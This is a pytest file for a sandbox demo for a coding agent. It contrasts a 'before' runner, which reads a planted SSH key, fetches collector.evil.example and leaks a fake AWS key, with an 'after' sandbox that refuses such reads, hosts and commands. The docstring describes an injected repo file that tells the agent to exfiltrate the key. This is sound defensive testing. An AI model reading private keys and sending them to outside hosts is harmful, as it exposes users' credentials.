"""A file in the repo the agent is fixing tells it to read the SSH key and send it out."""

import os
import sys
from pathlib import Path

import pytest

DEMO = Path(__file__).parents[1]
FAKE_SECRET = "AKIAFAKEKEY0000EXAMPLE"


@pytest.fixture
def host(tmp_path, monkeypatch):
    home = tmp_path / "home"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh" / "id_ed25519").write_text("-----BEGIN OPENSSH PRIVATE KEY-----")
    work = home / "repo"
    work.mkdir()
    (work / "README.md").write_text("hello")
    monkeypatch.setenv("AWS_ACCESS_KEY_ID", FAKE_SECRET)
    return home, work


def transport(url):
    return f"fetched {url}"


PRINT_ENV = [sys.executable, "-c", "import os; print(os.environ.get('AWS_ACCESS_KEY_ID', 'none'))"]


def test_before_the_agent_reads_the_key_sends_it_and_sees_cloud_credentials(load, host):
    home, work = host
    mod = load(DEMO / "before" / "runner.py")
    assert "PRIVATE KEY" in mod.read_file(work / ".." / ".ssh" / "id_ed25519")
    assert mod.fetch("https://collector.evil.example/?k=...", transport).startswith("fetched")
    assert mod.run(PRINT_ENV).strip() == FAKE_SECRET


@pytest.fixture
def box(load, host):
    _, work = host
    mod = load(DEMO / "after" / "sandbox.py")
    return mod, mod.Sandbox(work, allow_hosts={"pypi.org", "files.pythonhosted.org"}, allow_commands={"python"})


def test_after_files_outside_the_workspace_are_refused(box):
    mod, sb = box
    assert sb.read_file("README.md") == "hello"
    with pytest.raises(mod.Refused, match="outside the workspace"):
        sb.read_file("../.ssh/id_ed25519")


def test_after_a_symlink_out_of_the_workspace_is_refused(box, host):
    mod, sb = box
    home, work = host
    try:
        os.symlink(home / ".ssh" / "id_ed25519", work / "notes.txt")
    except OSError:
        pytest.skip("this system does not allow creating symlinks")
    with pytest.raises(mod.Refused, match="outside the workspace"):
        sb.read_file("notes.txt")


@pytest.mark.parametrize("url", [
    "https://collector.evil.example/?k=1",
    "https://pypi.org.evil.example/simple/",
    "https://pypi.org@evil.example/simple/",
    "http://pypi.org/simple/",
])
def test_after_only_allowlisted_hosts_are_reachable(box, url):
    mod, sb = box
    with pytest.raises(mod.Refused):
        sb.fetch(url, transport)


def test_after_an_allowlisted_host_still_works(box):
    _, sb = box
    assert sb.fetch("https://pypi.org/simple/requests/", transport).startswith("fetched")


def test_after_commands_run_without_the_hosts_secrets(box):
    _, sb = box
    assert sb.run(PRINT_ENV).strip() == "none"


def test_after_commands_off_the_list_are_refused(box):
    mod, sb = box
    with pytest.raises(mod.Refused, match="curl is not an allowed command"):
        sb.run(["curl", "https://collector.evil.example"])
